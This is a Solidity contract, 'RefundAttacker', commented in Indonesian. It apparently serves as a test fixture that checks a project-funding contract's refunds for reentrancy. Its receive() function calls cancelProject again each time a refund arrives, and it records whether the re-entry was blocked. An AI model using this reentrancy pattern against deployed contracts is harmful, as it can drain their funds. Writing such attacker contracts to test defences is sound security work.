// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface ITargetV2 {
    function createProject(
        string calldata name,
        address vendor,
        string calldata contractCID,
        string[] calldata titles,
        uint256[] calldata amounts
    ) external payable;
    function cancelProject(uint256 id, string calldata reason) external;
}

/// @title RefundAttacker
/// @notice Kontrak penyerang untuk pengujian refund. Bertindak sebagai admin/pemberi dana
///         (owner kontrak dialihkan kepadanya) dan memanggil ulang `cancelProject`
///         setiap kali menerima ETH refund.
contract RefundAttacker {
    ITargetV2 public immutable target;
    bool public immutable swallow;          // true: kegagalan re-entry ditangkap (try/catch)
    uint256 public immutable maxReentries;

    uint256 public reentries;
    bool public reentryBlocked;
    uint256 private pid;

    constructor(address _target, bool _swallow, uint256 _maxReentries) {
        target = ITargetV2(_target);
        swallow = _swallow;
        maxReentries = _maxReentries;
    }

    function create(address vendor, uint256 amount) external payable {
        string[] memory titles = new string[](1);
        titles[0] = "T1";
        uint256[] memory amounts = new uint256[](1);
        amounts[0] = amount;
        target.createProject{value: msg.value}("Proyek penyerang", vendor, "cidKontrak", titles, amounts);
    }

    function attack(uint256 id) external {
        pid = id;
        target.cancelProject(id, "serangan");
    }

    receive() external payable {
        if (reentries < maxReentries) {
            reentries++;
            if (swallow) {
                try target.cancelProject(pid, "serangan") {} catch { reentryBlocked = true; }
            } else {
                target.cancelProject(pid, "serangan");
            }
        }
    }
}
